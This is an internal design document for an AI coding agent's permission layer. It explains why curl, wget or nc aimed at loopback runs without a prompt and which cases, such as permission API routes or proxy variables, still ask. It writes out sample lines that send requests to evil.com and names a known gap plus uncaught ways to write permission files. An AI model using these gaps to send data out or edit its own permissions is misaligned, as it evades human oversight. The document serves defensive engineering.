---
type: Concept
title: Loopback network commands are auto-allowed (and what still asks)
description: Why a curl, wget, httpie or nc aimed at 127.0.0.0/8, ::1 or localhost does not prompt — the static allow in decideSingleCommand, the same exemption in the exfiltration, interpreter-effect and outbound-guard layers, the outbound guardrail's own loopback proof (guardrailLoopbackHost, shared isLocalhostName) which also treats *.localhost as loopback without widening the static auto-allow, and the several things that still turn a loopback line into an Ask (a permission or config route, a redirecting environment assignment, an unprovable target, or a `%`/glob in the path), and how the Jev judge proves a script's loopback destination from interpreter.resolved_args.
resource: internal/agent/permissions.go
tags:
  - permissions
  - auto-permission
  - loopback
  - localhost
  - network
  - bash
  - self-escalation
timestamp: 2026-12-23T10:46:05Z
---
# Loopback network commands are auto-allowed (and what still asks)

A network command whose target provably stays on this host is auto-allowed
without a prompt. That answers "why does `curl http://localhost:…` not ask?"
and, just as often, the follow-up "so why did *my* loopback curl ask?" — which
is a different rule, covered under [What still asks](#what-still-asks).

The rationale is the same in every layer: a connection that cannot leave the
machine cannot exfiltrate anything, so it costs no human round trip.

## The static auto-allow

`decideSingleCommand` (`internal/agent/permissions.go`) holds two loopback
allows. Both sit after the hard blocks, the user bans and the harmful-command
ask, so a loopback target never buys a destructive form an automatic pass:

- `isLoopbackNetcat`, called from `decideSingleCommand` — `nc`
  or `ncat` whose host argument is loopback (`netcatHostIsLoopback`).
- `isLoopbackNetworkCommandWithVars`, called from `decideSingleCommand` —
  `curl`, `wget`, `http`, `https` targeting loopback, decided by
  `subprocessTargetsLocalhostWithVars`.

The `WithVars` form exists because the caller runs once per fragment while a
`p=8080` assignment is its own fragment: without the whole line's integer
assignments, a loopback URL in a later fragment cannot see the assignment its
`"$p"` depends on.

The port may be a shell variable only when the line proves it numeric. There are three proofs: a same-line integer assignment, a numeric `for` list, and the desktop port-file read `PORT=$(cat ~/.config/opencode/desktop-port 2>/dev/null || echo 4096)` as the first statement, which `foldTrustedPortRead` folds to a number. The [loopback port-variable gotcha](../gotchas/loopback-curl-shell-port-variable.md) has the full table of accepted and rejected forms, and [the desktop port file section](../gotchas/loopback-curl-shell-port-variable.md#the-desktop-port-file-as-a-proof-2026-12-23) covers the checks made at decision time.

A curl cookie jar is not a target. The value of `-c` or `--cookie-jar`, or a
short bundle whose last letter is `c` (`-sc jar`), is the file curl writes
cookies to. The loopback walk skips that next word when it is a plain file name
(`curlCookieJarValueIndexes` and `isCookieJarFilename`, `internal/agent/permission_interpreter.go:965` and `:1092`; the skip is at `:937`), so
`curl -c jar http://localhost/` stays loopback. The skip also needs
`curlCookieJarOptionProvable` (`permission_interpreter.go:1047`): the word before
the `-c` must be unable to take a value. That is a non-dash word, a long `--x=y`
(its value is attached), or a known boolean flag; a short bundle is provable only
when the letters before its `c` are all boolean. Any other word before it may be
an option the table does not know, and that option could take `-c` as its value,
so `curl --capath -c evil.com http://localhost/` is not loopback. A value that could be a URL, a
flag, a glob, an expansion or an operator is still a possible target. `wget -c`
(continue) is unaffected, because the skip is curl-only. The jar is a write for
the escalation guard too; see [The file targets beside it](#the-file-targets-beside-it).

Loopback here is `127.0.0.0/8`, `::1` and the exact name `localhost`
(`isLoopbackHost`, via `netip.Addr.IsLoopback`; reached through
`isLocalhostDomain`). The allow path is
narrower than the guard's: `app.localhost`, `localhost.`, `0.0.0.0` and the
inet_aton shorthands are **not** loopback here and fall to the normal rules,
while the self-escalation guard does read them as loopback
(`isLoopbackHostForPermissionGuard`). The two predicates must not drift together. Pinned by
`TestLoopbackCarveOutToleratesNumericPortVariable` and
`TestLoopbackCarveOutRejectsUnprovenPortVariable`
(`internal/agent/permissions_loopback_portvar_test.go`), and by the loopback-nc
case in `internal/agent/permissions_test.go`.

## The same exemption elsewhere

The carve-out is a shared premise, not one check:

| Layer | Where | Effect |
|---|---|---|
| Exfiltration risk | `isExfiltrationRiskCommandWithVars` | Secrets in headers or data sent to loopback are never "harmful"; returns `false` before the curl/wget/httpie risk tables. |
| Interpreter effects | `permission_interpreter.go:557` | A network subprocess is skipped when `subprocessTargetsLocalhost` holds, so `verifyInterpreterEffects` does not deny it. Pinned by the `loopback network targets auto-allow` subtest of `TestVerifyInterpreterEffects`. |
| Outbound-network guard | `network_guard_typesafe.go:28` | Scope is **non-loopback only**: a request that provably stays on this host is never escalated to the judge. The guardrail keeps its own loopback proof (`guardrailLoopbackHost`, `network_guard_typesafe.go:232`) that also treats `*.localhost` as loopback via the shared `isLocalhostName` (`permissions.go:1390`) — without widening the static auto-allow predicates — and a redirecting environment assignment voids it. The bash proof uses the same numeric-port proof as the static allow: `wholeLineNumericVars` (`network_guard_typesafe.go:453`) reads the whole line, so a `PORT=` assignment or the desktop port-file read counts. Pinned by `TestNetworkGuardBashLoopbackIsNotJudged`. |
| Jev permission judge, script source | `permission_judge.txt` loopback bullet, fed by `interpreter.resolved_env` and `interpreter.resolved_args` | A destination counts as loopback only when the source or a verified fact shows it. See [The Jev judge on a script](#the-jev-judge-on-a-script). |

A connection-redirecting flag (`--proxy`, `--resolve`, `-x`, `--connect-to`, …)
voids the proof, because `curl -x proxy http://localhost/` still leaves the
machine — see `TestLoopbackCarveOutRejectsConnectionRedirectFlags`.

## The outbound guardrail's own loopback proof

The static auto-allow above is narrow on purpose: `app.localhost`, `localhost.`,
`0.0.0.0` and the inet_aton shorthands are **not** loopback there. The
outbound-network guardrail (`internal/agent/network_guard_typesafe.go`) keeps
its own, slightly broader proof so a `*.localhost` target (RFC 6761 reserves
the whole TLD for loopback) does not reach the Jev judge:

- `guardrailLoopbackHost` (`network_guard_typesafe.go:232`) returns
  `isLocalhostDomain(host) || isLocalhostName(host)`. It covers `127.0.0.0/8`,
  `::1`, `localhost`, `localhost.` and every `*.localhost` name
  (`demo.connect.localhost`, `x.localhost.`). It stays narrower than the
  permissive self-escalation guard: no unspecified address (`0.0.0.0`, `::`)
  and no inet_aton shorthands.
- `isLocalhostName` (`permissions.go:1390`) is the shared helper. It accepts
  the exact name `localhost` and a real `*.localhost` name (at least one
  non-empty label before `.localhost`, optional trailing dot,
  case-insensitive), and rejects `.localhost`, `..localhost`, `foo..localhost`,
  `localhost.evil.com`, `evil-localhost.com` and `foo.localhost.evil.com`. It
  is reused by `isLoopbackHostForPermissionGuard` (`permissions.go:1412`) but
  **not** by `isLoopbackHost`, `isLocalhostDomain` or `isLocalNetworkHost`,
  which stay narrow as the static auto-allow requires.
- `urlEgressTarget` (`network_guard_typesafe.go:248`) uses
  `guardrailLoopbackHost` for its URL loopback, so webfetch, browser and the
  media `base_url` targets share one derivation.
- `bashEgressTargets` (`network_guard_typesafe.go:428`) uses
  `subprocessTargetsGuardrailLoopback` (`network_guard_typesafe.go:241`, the
  whole-line proof via `subprocessTargetsHostWithVars(..., guardrailLoopbackHost)`)
  for the loop-variant check too. `bashEgressTargets` computes the line's `numericVars` once, with `wholeLineNumericVars` (`network_guard_typesafe.go:453`), and passes them in, so a `PORT=` assignment or the desktop port-file read counts here as it does in the static allow. A non-empty `lineEnv` — a redirecting
  environment assignment such as `HTTPS_PROXY=...`, detected by
  `lineRedirectSignalAll` (`permissions.go:5385`) — now forces `Loopback:
  false`, so pre-existing env-proxy requests that previously skipped the
  guardrail now escalate. `subprocessTargetsLocalhost` and the static
  auto-allow are unchanged.

Caveat (user-approved): RFC 6761 says `*.localhost` resolves to loopback, and
curl/systemd-resolved do so, but a minimal Linux resolver may still query DNS.
The guardrail skip is only its own Ask; the static exfiltration/harmful checks
and the normal permission layer still run. A plain curl in-root on `*.localhost`
reaches the same normal auto-allow path as `localhost`; uploads remain gated.

## The Jev judge on a script

A script run (`node tool.mjs …`, `python3 tool.py …`) is also judged on its
source. The judge applies the loopback rule to each destination in that source,
and it treats a destination as proven only from text ocode has verified. Two
facts carry the proof past literals in the source:

- `interpreter.resolved_env`: the environment values the source reads
  (`os.environ[...]`, `os.getenv`). Secret-looking names stay `<redacted>`.
- `interpreter.resolved_args`: the literal words after the script, in order.
  The first is `process.argv[2]` in node and bun, and `sys.argv[1]` in python.
  `interpreterResolvedArgs` (`internal/agent/permission_interpreter_env.go`)
  builds it, and `buildTypesafePermissionState`
  (`internal/agent/permission_typesafe.go`) attaches it whenever the source was
  acquired. When the source could not be acquired, the source is marked
  unavailable and no argv is sent.

`resolved_args` is a prefix, on purpose:

- It stops at the first word containing `$`, a backtick, `*`, `?`, `[`, `{` or
  `%`. An expansion shifts every later position, and quoting is gone after
  parsing, so no later word can be shown as what the script receives.
- Only `script_file` runs get it. A bun entrypoint joined with `--cwd` does not
  match the entrypoint word, so `resolved_args` is absent for that run. Absent
  means unproven, so the destination counts as off-host (fails closed).
- A secret-looking word keeps its position as `<redacted>`.

The fact allows nothing by itself. A script whose loopback URL arrives as its
first argument is loopback once `resolved_args` shows that URL. An argument that
is not listed, or a `<redacted>` entry, is not proven, and the normal network
rules apply to it.

## What still asks

Several independent rules turn a loopback line into an Ask. None is the
auto-allow above, and none is the Jev judge — all are static, so no confidence
score is involved and no prefix rule can be persisted to satisfy them.

### 1. A permission or config route on loopback

`permissionApiLoopback` is called from `isPermissionEscalation`, which `Decide`
calls above the YOLO and sandbox auto-allow shortcuts, so it applies in **every**
mode. It asks when a network client on the line can reach `/api/permissions*`,
`/api/config` or `/api/config/*`, `/api/upstash*`, or `/api/mcp*`.

`isPermissionAPIPath` reads the path from the raw
request token, cleaned and lowercased, and does **not** percent-decode it: any
`%` in a loopback path asks outright. A glob or expansion in the path, host or
userinfo asks too; a port expansion is exempt only when the shell proves it
numeric (`tokenMayReachPermissionRoute` and `loopbackAuthoritySafe`). Pinned by
`TestPermissionApiLoopbackCoversConfigPermissionRoutes`,
`TestPermissionApiLoopbackFailsClosedOnGlobsAndExpansions` and
`TestIsPermissionAPIPath`.

A proven desktop port-file read does not exempt this route. `PORT=$(cat ~/.config/opencode/desktop-port 2>/dev/null || echo 4096); curl "http://127.0.0.1:$PORT/api/permissions"` still asks, because the route is read from the text, not the port (`TestDesktopPortProvenReadStillAsksForEscalation`).

The label is `bash.prefix.permission.escalation`, and it is **synthetic**:
`IsSyntheticBashPrefix` (`internal/agent/bash_prefix_candidates.go:20`) rejects
every `permission.*` prefix, so offering it as an "always allow" rule is a
no-op. The fix is to change the command, not to add a rule.

### 2. A redirecting environment assignment beside a network client

The same guard's first branch asks when `lineRedirectSignalAll` names a
redirecting variable or builtin anywhere on the line and `lineHasNetworkClient`
sees a client. The check is line-wide and
order-independent, because a loop, function or brace group can run the
assignment before the client.

The same line-wide scan flags a `source`, `.` or `eval` word, but only in
command position. `sourcingWordIsArgument` (`internal/agent/permissions.go`)
clears a word that is provably an argument of an ordinary command in its own
segment, so `grep -c . f` and `echo eval` are not signals. Every doubt keeps the
word flagged: a reserved word or a `command`, `builtin` or `exec` wrapper heads
its segment, the head is not a plain command name, or the line has a backtick, a
newline or a `$(`. The last case is `segmentsSplitReliably`, which `lineRedirectSignalAll` passes
into `lineRedirectSignal` as `trusted`.

The redirect names come from one shared predicate, `isRedirectEnvName`
(`internal/agent/network_guard_typesafe.go`): every `*_proxy` name in either
case except `NO_PROXY`, plus `ALL_PROXY`, `HTTPIE_CONFIG_DIR`, `SYSTEM_WGETRC`,
`WGETRC`, `CURL_HOME`, `CURL_CA_BUNDLE`, `SSL_CERT_FILE`, `SSL_CERT_DIR`,
`REQUESTS_CA_BUNDLE`, `XDG_CONFIG_HOME` and `HOME`.

So `HOME=/tmp/h /tmp/ocode serve … >/tmp/log 2>&1 & … curl
http://127.0.0.1:4199/` asks, while the same line without the `HOME=`
assignment, or with the `curl` split into its own call, does not. `FOO=bar curl
…` with an unrelated name is unaffected. Wrappers (`env`, `sudo`, `command`,
`exec`, `nohup`, `nice`, `timeout`, leading assignments) are peeled per segment
by `effectiveCommandWords`, so the real client is judged. Pinned by the
assignment cases in `TestPermissionApiLoopbackRedirectedRoutes`
(`internal/agent/permissions_loopback_proof_test.go`).

### 3. A target the text cannot prove loopback

The proof is textual, so it fails closed. The exception is the desktop port file, whose content is read at decision time when it proves a port (see [the desktop port file section](../gotchas/loopback-curl-shell-port-variable.md#the-desktop-port-file-as-a-proof-2026-12-23)). A curl or wget whose target arrives
through a variable or a function argument (`curl $A "$2"`, `curl -s $A https://…`)
cannot be read off the text and asks, even beside a literal loopback URL: curl
and wget fetch every positional URL, so the variable may name any host
(`bareExpansionTarget`, `permissions.go`). A scheme-less dotted host, a
`--resolve`/`--proxy` redirect and an unproven port variable all void the proof
too — see `TestLoopbackCarveOutRejectsUnprovenPortVariable`.

### 4. A `%` or a glob in a loopback path

Any `%` in a loopback path asks outright, because the guard does not
percent-decode and `%70ermissions` is not readable as a route. A glob or
expansion character (`*`, `?`, `[`, `{`, `$`, a backtick, a backslash) in the
path, host or userinfo asks as well, since the route it reaches cannot be read
off the text (`isPermissionAPIPath`;
`TestPermissionApiLoopbackFailsClosedOnGlobsAndExpansions`).

### 5. The harmful-command ask runs first

The harmful and exfiltration asks sit **above** the loopback allow in
`decideSingleCommand`, so a loopback target never buys a destructive form an
automatic pass. A loopback curl carrying a file upload or an env-var header is
still judged on that risk, not waved through by the loopback rule.

## The file targets beside it

`isPermissionEscalation` is the union of that loopback guard and
`escalationWriteTarget`, which asks when a command writes a permission-defining
file: a project `.ocode/settings.json` or `.claude/settings.json` anywhere in
the tree, or the ocode global config files that gate permissions
(`ocodeconfig.json`, `opencode.json`, `autopermission-prompt.md`,
`smartpermission-prompt.md`) — see `isPermissionConfigTarget`. That function
also matches the cloud connector store through `isCloudConnectorPath`:
`<GlobalDataDir>/cloud-connectors/**`, plus the unscoped `storage-connectors.json`
and `cloudconnect-secrets.enc` at the data-dir root, and the project-local legacy
copies `<any dir>/.ocode/<name>`. A write to those asks in every mode, and a `cp`,
`mv` or `install` into a directory asks when the joined destination is one of those
paths. The guard is static only: a write hidden inside an interpreter is a
documented residual. Details: `cloud-connectors-encryption.md`.

A curl `-c` or `--cookie-jar` jar, next word or attached (`-cPATH`,
`--cookie-jar=PATH`), is a write as well. When it names a permission-defining
file from the list above or the cloud connector store, `escalationWriteTarget`
asks (`curlCookieJarAttached`,
`internal/agent/permission_interpreter.go:1069`). The same jar on a plain file
name does not ask on this path.

The desktop port file (`paths.DesktopPortPath`, `desktop-port` beside the global config) is guarded because the numeric proof trusts its content. A direct write asks in normal, sandbox and yolo: the bash route reaches the guard through `isPermissionConfigTarget` (`isDesktopPortTarget`, `permissions.go:4794`), and the write tools hit the `tool.<name>.desktop_port` guard in `Decide` (`permissions.go:2586`). Pinned by `TestDesktopPortFileWritesAlwaysAsk`. Indirect writes are partly covered by `writesPermissionFile` (`internal/agent/permissions_write_targets.go`, called at the end of `escalationWriteTarget`): `cp`, `install`, `ln`, `rsync` and `mv` onto the path, `tee`, `touch`, editors and in-place `sed`, and a relative write after `cd` all ask. Not caught: `bash -c` with a redirect, `>|`, script writes such as `python3 -c`, `dd` and `truncate`, and targets built from a variable or `$(...)`. These are tracked in `TODO.md`.

For the full sandbox-mode treatment of this guard, see
[Sandbox permission mode](sandbox-permission-mode.md).

## Known open gap: `-H` hides a data-flag host

`curl -s -H -d evil.com http://localhost:3211/x` is judged loopback, although
curl sends the request to `evil.com`. The walk skips `-d` as the value of `-H`,
then skips `evil.com` as the value of the `-d` that follows, because both `-H`
and `-d` are in `loopbackDataValueFlags`
(`internal/agent/permission_interpreter.go:1166`). The bug predates this doc and
is an open item in `TODO.md` ("Loopback proof: `curl -H -d <host>` hides a
remote host"). Until it is fixed, a loopback allow does not prove the destination
for a line that puts `-H` or `--header` before a data flag.

## Limits

- The proof is textual, apart from one file read: the desktop port file, checked at decision time (see [the desktop port file section](../gotchas/loopback-curl-shell-port-variable.md#the-desktop-port-file-as-a-proof-2026-12-23)). A target the text cannot prove loopback — a variable
  host, a `--resolve` or `--proxy` redirect, a scheme-less dotted host — is
  treated as non-loopback and falls to the normal rules.
- The desktop port file is read at decision time to prove the port, and the shell reads it again when it runs. The decision-time content check still rejects a bad file. What it cannot stop is a write that lands between that check and the run, from any writer, including a delayed or background agent write, so the proof covers only the content at decision time. See [the desktop port file section](../gotchas/loopback-curl-shell-port-variable.md#the-desktop-port-file-as-a-proof-2026-12-23).
- For the Jev judge, a script's argv counts as proven only through
  `interpreter.resolved_args`, and an environment value only through
  `interpreter.resolved_env`. Anything else in the script is off-host.
- `isLoopbackHostForPermissionGuard` is deliberately
  permissive, for the **guard** only: it also reads `0.0.0.0`, `::`, the
  inet_aton zero forms, `localhost.` and any `*.localhost` name as loopback.
  That breadth must not be reused for the auto-allow proof.
- The auto-allow is a static allow. A hard block and a `/ban` prefix deny still
  win, and locked mode denies bash outright. It is **not** overridden by a
  tool-level `bash: deny`: that rule is only the fall-through, so every
  auto-allow (this one, and the read-only allowlists for `ls`/`echo`) returns
  before it. That is systemic, not loopback-specific.